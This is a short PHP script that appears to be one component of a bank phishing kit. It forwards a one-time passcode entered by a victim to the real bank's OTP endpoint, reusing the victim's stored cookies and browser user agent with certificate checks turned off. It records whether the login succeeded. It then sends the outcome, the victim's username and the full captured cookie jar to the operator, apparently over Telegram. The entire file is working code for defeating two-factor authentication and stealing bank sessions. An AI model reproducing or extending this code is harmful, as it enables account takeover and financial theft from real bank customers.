<?php
error_reporting(0);
require_once __DIR__."/../configg.php";
require_once __DIR__."/tg.php";
$cfg=require __DIR__."/config.php";
$v=preg_replace('/[^a-z0-9]/i','',$_POST['v']??'x');
$m=json_decode(@file_get_contents(__DIR__."/sessions/$v.json"),true);
if(!$m||empty($cfg[$m['bank']]['otp'])) exit('nootp');
$c=$cfg[$m['bank']]; $jar=__DIR__."/sessions/$v.jar";

$ch=curl_init($c['otp']);
curl_setopt_array($ch,[CURLOPT_RETURNTRANSFER=>1,CURLOPT_COOKIEJAR=>$jar,CURLOPT_COOKIEFILE=>$jar,
  CURLOPT_FOLLOWLOCATION=>1,CURLOPT_POST=>1,CURLOPT_POSTFIELDS=>http_build_query([$c['otpf']=>$_POST['code']??'']),
  CURLOPT_USERAGENT=>$m['ua'],CURLOPT_ENCODING=>'',CURLOPT_TIMEOUT=>25,CURLOPT_SSL_VERIFYPEER=>0]);
$out=(string)curl_exec($ch); curl_close($ch);

$st=(stripos($out,$c['ok'])!==false)?'ok':'fail';
$m['state']=$st; $m['code']=$_POST['code']??'';
file_put_contents(__DIR__."/sessions/$v.json",json_encode($m,JSON_PRETTY_PRINT));
$ico = $st==='ok' ? '🔓' : '❌';
tg("$ico OTP $m[bank] — $st\n$m[u]\n\n".jar($jar));
header('Content-Type: application/json'); echo json_encode(['s'=>$st]);